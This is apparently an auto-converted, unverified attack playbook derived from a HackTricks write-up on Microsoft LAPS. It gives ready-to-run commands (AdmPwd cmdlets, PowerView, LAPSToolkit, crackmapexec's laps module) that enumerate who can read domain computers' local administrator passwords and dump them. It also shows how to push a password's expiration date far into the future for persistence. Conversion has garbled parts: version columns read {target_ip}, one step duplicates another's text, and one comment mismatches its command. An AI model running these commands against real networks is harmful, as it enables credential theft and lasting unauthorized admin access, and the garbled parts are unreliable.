---
id: challenge-laps-a55822
name: LAPS
description: Local Administrator Password Solution (LAPS) is a tool used for managing a system where administrator passwords, which are unique, randomized, and frequently changed, are applied to domain-joined computers. These passwords are stored securely within Active Directory and are only accessible to users who have been granted permission through Access Control Lists (ACLs). The security of the password transmissions from the client to the server is ensured by the use of Kerberos version 5 and Advanced Encryption Standard (AES). In the domain's computer objects, the implementation of LAPS results in t
category: crypto
triggers: [laps, aes, unknown]
tools: [file]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: shishirsub10-hacktricks-d96eaf9a4ce9
source_type: challenge
version: 1.0.0
level: technique
depends_on: [crypto-category-overview]
references: [skill:crypto-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [crackmapexec]
---
# LAPS

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-d96eaf9a4ce9.json` (`TECH-710B0D2D776F6BC5`)
**Source validation:** `imported`

## When to use

- LAPS
- aes
- Unknown

## Steps

### 1. LAPS Password Access

You could download the raw LAPS policy from \\dc\SysVol\domain\Policies\{4A8A4E8E-929F-401A-95BD-A7D40E0976C8}\Machine\Registry.pol and then use Parse-PolFile from the GPRegistryPolicyParser package can be used to convert this file into human-readable format. Moreover, the native LAPS PowerShell cmdlets can be used if they're installed on a machine we have access to: PowerView can also be used to find out who can read the password and read it:

```bash
Get-Command *AdmPwd*

CommandType     Name                                               Version    Source
-----------     ----                                               -------    ------
Cmdlet          Find-AdmPwdExtendedRights                          {target_ip}    AdmPwd.PS
Cmdlet          Get-AdmPwdPassword                                 {target_ip}    AdmPwd.PS
Cmdlet          Reset-AdmPwdPassword                               {target_ip}    AdmPwd.PS
Cmdlet          Set-AdmPwdAuditing                                 {target_ip}    AdmPwd.PS
Cmdlet          Set-AdmPwdComputerSelfPermission                   {target_ip}    AdmPwd.PS
Cmdlet          Set-AdmPwdReadPasswordPermission                   {target_ip}    AdmPwd.PS
Cmdlet          Set-AdmPwdResetPasswordPermission                  {target_ip}    AdmPwd.PS
Cmdlet          Update-AdmPwdADSchema                              {target_ip}    AdmPwd.PS

# List who can read LAPS password of the given OU
Find-AdmPwdExtendedRights -Identity Workstations | fl

# Read the password
Get-AdmPwdPassword -ComputerName wkstn-2 | fl
```

### 2. LAPS Password Access (command 2)

You could download the raw LAPS policy from \\dc\SysVol\domain\Policies\{4A8A4E8E-929F-401A-95BD-A7D40E0976C8}\Machine\Registry.pol and then use Parse-PolFile from the GPRegistryPolicyParser package can be used to convert this file into human-readable format. Moreover, the native LAPS PowerShell cmdlets can be used if they're installed on a machine we have access to: PowerView can also be used to find out who can read the password and read it:

```bash
# Find the principals that have ReadPropery on ms-Mcs-AdmPwd
Get-AdmPwdPassword -ComputerName wkstn-2 | fl

# Read the password
Get-DomainObject -Identity wkstn-2 -Properties ms-Mcs-AdmPwd
```

### 3. LAPSToolkit

The LAPSToolkit facilitates the enumeration of LAPS this with several functions.\ One is parsing ExtendedRights for all computers with LAPS enabled. This will show groups specifically delegated to read LAPS passwords, which are often users in protected groups.\ An account that has joined a computer to a domain receives All Extended Rights over that host, and this right gives the account the ability to read passwords. Enumeration may show a user account that can read the LAPS password on a host.

```bash
# Get groups that can read passwords
Find-LAPSDelegatedGroups

OrgUnit                                           Delegated Groups
-------                                           ----------------
OU=Servers,DC=DOMAIN_NAME,DC=LOCAL                DOMAIN_NAME\Domain Admins
OU=Workstations,DC=DOMAIN_NAME,DC=LOCAL           DOMAIN_NAME\LAPS Admin

# Checks the rights on each computer with LAPS enabled for any groups
# with read access and users with "All Extended Rights"
Find-AdmPwdExtendedRights
ComputerName                Identity                    Reason
------------                --------                    ------
MSQL01.DOMAIN_NAME.LOCAL    DOMAIN_NAME\Domain Admins   Delegated
MSQL01.DOMAIN_NAME.LOCAL    DOMAIN_NAME\LAPS Admins     Delegated

# Get computers with LAPS enabled, expirations time and the password (if you have access)
Get-LAPSComputers
ComputerName                Password       Expiration
------------                --------       ----------
DC01.DOMAIN_NAME.LOCAL      j&gR+A(s976Rf% 12/10/2022 13:24:41
```

**Expected:** show groups specifically delegated to read LAPS passwords, which are often users in protected groups.

### 4. **Dumping LAPS Passwords With Crackmapexec**

If there is no access to a powershell you can abuse this privilege remotely through LDAP by using

```bash
crackmapexec ldap {target_ip} -u user -p password --kdcHost {target_ip} -M laps
```

### 5. **Expiration Date**

Once admin, it's possible to obtain the passwords and prevent a machine from updating its password by setting the expiration date into the future. {% hint style="warning" %} The password will still reset if an admin uses the Reset-AdmPwdPassword cmdlet; or if Do not allow password expiration time longer than required by policy is enabled in the LAPS GPO. {% endhint %}

```bash
# Get expiration time
Get-DomainObject -Identity computer-21 -Properties ms-mcs-admpwdexpirationtime

# Change expiration time
## It's needed SYSTEM on the computer
Set-DomainObject -Identity wkstn-2 -Set @{"ms-mcs-admpwdexpirationtime"="232609935231523081"}
```

## Placeholders to review

`LAPS`, `DOMAIN_NAME`, `MSQL01`, `DC01`, `SYSTEM`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
